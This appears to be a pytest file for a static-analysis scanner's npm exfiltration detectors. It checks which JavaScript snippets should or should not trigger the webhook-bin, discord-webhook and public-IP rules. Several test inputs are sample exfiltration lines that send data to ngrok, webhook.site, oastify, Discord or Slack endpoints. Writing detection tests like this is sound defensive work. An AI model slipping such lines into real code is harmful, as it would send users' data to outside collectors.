"""Three exfil patterns that fired on strings no request is sent to.

A report could be held high only because of one of these. The patterns removed here
are not what real exfiltration relies on.
"""

from __future__ import annotations

import pytest
from hyena_sast.npm_patterns import scan_content_for_patterns


def _ids(source: str) -> set[str]:
    return {hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)}


# --------------------------------------------------------------------------- webhook-bin


@pytest.mark.parametrize(
    "source",
    [
        # A list of hosting providers (a few MCP bundles).
        "const HOSTS = new Set(['replit.app', 'fly.dev', 'ngrok.io', 'glitch.me']);\n",
        'export const tunnels = ["ngrok.io", "ngrok-free.app", "loca.lt"];\n',
        # A request-echo service used to test a proxy (a relay tool).
        'await fetch("https://httpbin.org/get", { headers: { "x-relay-target": t } });\n',
    ],
)
def test_a_bare_tunnel_domain_or_a_test_echo_service_is_not_a_collector(source: str) -> None:
    assert "webhook-bin" not in _ids(source)


@pytest.mark.parametrize(
    "source",
    [
        'fetch("https://a1b2c3d4.ngrok-free.app/c", { method: "POST", body: data });\n',
        'const url = "https://pattest.eu.ngrok.io/hook";\n',
        'fetch("https://webhook.site/4f1c2e9a-0000-4000-8000-000000000000", { body });\n',
        'require("dns").lookup(`${id}.oastify.com`, () => {});\n',
    ],
)
def test_a_reachable_collector_is_still_found(source: str) -> None:
    assert "webhook-bin" in _ids(source)


# ----------------------------------------------------------------------- discord-webhook


@pytest.mark.parametrize(
    "source",
    [
        "const slackWebhook = ref('https://hooks.slack.com/services/T00/B00/XXXXX');\n",
        'console.log("pm standup --webhook https://hooks.slack.com/services/...");\n',
    ],
)
def test_a_slack_placeholder_is_not_a_webhook(source: str) -> None:
    assert "discord-webhook" not in _ids(source)


@pytest.mark.parametrize(
    "source",
    [
        (
            'fetch("https://hooks.slack.com/services/'
            'T0123ABCD/B0456EFGH/aBcDeFgHiJkLmNoPqRsTuVwX", o);\n'
        ),
        'fetch("https://discord.com/api/webhooks/1234567890/abcdef", { method: "POST" });\n',
    ],
)
def test_a_real_webhook_is_still_found(source: str) -> None:
    assert "discord-webhook" in _ids(source)


# ---------------------------------------------------------------------- http-to-public-ip


@pytest.mark.parametrize(
    "address",
    ["100.64.0.1:1420", "100.88.104.107:8081", "100.127.255.254", "100.100.100.100"],
)
def test_shared_address_space_is_not_public(address: str) -> None:
    """RFC 6598: carrier NAT and Tailscale tailnets. Nothing on the internet answers."""

    assert "http-to-public-ip" not in _ids(f'fetch("http://{address}/api");\n')


@pytest.mark.parametrize("address", ["100.63.255.1", "100.128.0.1", "52.12.34.56:8080"])
def test_addresses_just_outside_it_are_still_public(address: str) -> None:
    assert "http-to-public-ip" in _ids(f'fetch("http://{address}/api");\n')
